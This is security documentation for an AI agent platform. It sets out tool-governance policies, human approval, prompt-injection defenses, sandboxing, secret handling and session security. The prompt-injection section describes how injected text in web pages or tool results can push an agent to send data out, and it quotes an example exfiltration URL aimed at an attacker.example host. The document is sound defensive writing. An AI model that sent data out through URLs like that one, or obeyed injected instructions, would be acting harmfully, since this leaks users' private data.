# Security

## Governance policies

Each agent has policies, enforced by the [runtime](harness.md) on every tool call:

| Policy | Default | Effect |
|---|---|---|
| `blocked_tools` | empty | These tools are always refused. Patterns allowed (for example `github_*`). |
| `allowed_tools` | empty | When set, only these tools may run. |
| `require_approval_tools` | empty | These tools always wait for a human approval. |
| `require_human_approval` | off | High-impact actions (tools declared destructive, or mutating SQL) wait for approval. |
| `read_only_sql` | off | SQL statements that modify data are refused. |
| `untrusted_content_guard` | **on** | Once the run has read outside content (web pages, open-world tools), tools that can reach outside systems need approval, and so do page reads whose URL carries a large payload. The state is shared with sub-agents in both directions. |
| `dlp_filter_active` | off | API keys, bearer tokens and email addresses are redacted before messages and traces are stored. |

A refused call is returned to the agent as an error with an instruction not to retry; it never
reaches the tool.

## Human approval

When a call needs approval, the run pauses and the user sees the tool, its arguments and the
reason. Only the user who started the run can approve or reject it. A rejection, or no answer in
time, is reported to the agent, which must respect it.

## Prompt injection

Documents, web pages and tool results can contain text written to manipulate the agent.

- Tool outputs are **framed as untrusted data** and the agent is instructed never to follow
  instructions found in them.
- Outputs are **scanned for injection patterns**; matches add a visible warning around the data and
  are logged.
- The **untrusted content guard** stops the most damaging outcome, data being sent out: after
  reading outside content, actions toward outside systems need a human. It also covers:
  - **reads that smuggle data in their URL** (`https://attacker.example/?d=<your data>`): a URL
    with a long query string or path segment needs approval;
  - **sub-agents**: a sub-agent started after the agent read outside content is guarded from its
    first step, and outside content a sub-agent reads guards the agent that receives its result.
- Sub-agents receive only a self-contained task, never the raw conversation.

No model is immune to prompt injection; these layers reduce the impact. Keep sensitive agents on
`allowed_tools` and approvals.

## Isolation

- **Workspaces**: every query is filtered by workspace, including knowledge search (with a second
  check on the results) and spreadsheet tables (one schema and one read-only role per workspace).
- **Access control**: role-based permissions on every endpoint, and per-agent visibility.
- **MCP sandbox**: local MCP servers run in disposable containers without capabilities, with
  resource limits and no network unless needed. See [tools and MCP](tools-and-mcp.md#sandbox).
- **SSRF protection**: remote MCP URLs resolving to private or internal addresses are refused.

## Logs

Server logs record the shape of each tool call (tool name, argument names, duration, output size)
and errors with secrets masked. Arguments and results, which may hold personal data, are only in
the run's trace, behind access control.

## Secrets

- Provider keys, MCP secrets and SSO/email secrets are **encrypted at rest** with a key derived
  from `SECRET_KEY`, decrypted only when used, and returned masked by the API.
- A masked value sent back by a form keeps the stored secret.
- Programmatic API keys and invitation, reset and session tokens are stored **hashed**.
- Self-hosted instances refuse to start with the default or a short `SECRET_KEY`.

## Accounts and sessions

- Passwords are hashed with Argon2id.
- Short-lived access tokens (15 minutes) and rotating refresh tokens in HttpOnly cookies; reuse of
  a stolen refresh token revokes the whole session family.
- Email verification on sign-up; invitations prove the address on their own.
- Rate limits on sign-in and chat endpoints.
- Enterprise SSO (OpenID Connect) with optional allowed email domains.

## Audit

Security-relevant actions (sign-ins, member and role changes, API keys, instance settings,
password reset links) are written to the workspace's audit log. See
[administration](administration.md#audit-log).

## Reporting a vulnerability

Please report security issues privately to the maintainers through GitHub's private vulnerability
reporting on the repository, not in a public issue.
